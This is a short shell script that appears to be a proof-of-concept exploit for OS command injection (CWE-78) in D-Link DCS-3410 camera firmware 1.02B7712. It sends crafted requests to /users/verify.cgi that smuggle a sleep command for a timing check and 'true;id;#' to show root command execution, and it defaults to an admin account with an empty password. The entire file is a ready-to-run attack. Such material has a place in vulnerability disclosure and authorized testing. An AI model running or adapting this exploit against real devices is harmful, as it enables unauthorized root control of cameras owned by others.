#!/bin/sh
# D-Link DCS-3410 1.02B7712 - OS command injection (CWE-78)
# usage: ./poc.sh <device-ip> <user:pass>
# Proves execution by response timing and by reflecting the
# output of `id` in the HTTP response. 

set -u
IP=${1:?usage: poc.sh <device-ip> <user:pass>}
CRED=${2:-admin:}
B="http://$IP"

echo "[*] target $B as $CRED"

echo "[*] 1) baseline"
t0=$(curl -s -o /dev/null -w '%{time_total}' -m 20 -u "$CRED" "$B/users/verify.cgi?a=1")
echo "    $t0 s"

echo "[*] 2) command substitution: a=\$(sleep 3)"
t1=$(curl -s -o /dev/null -w '%{time_total}' -m 20 -u "$CRED" "$B/users/verify.cgi?a=%24(sleep%203)")
echo "    $t1 s"
if [ "$(echo "$t1 > 2.5" | bc 2>/dev/null || echo 0)" = "1" ]; then
    echo "    => injected command executed"
else
    echo "    => check manually (expected ~3 s vs ~0.4 s)"
fi

echo "[*] 3) root command execution: true;id;#"
echo "    response:"
curl -s -m 20 -u "$CRED" "$B/users/verify.cgi?true%3Bid%3B%23" | head -3 | sed 's/^/      /'
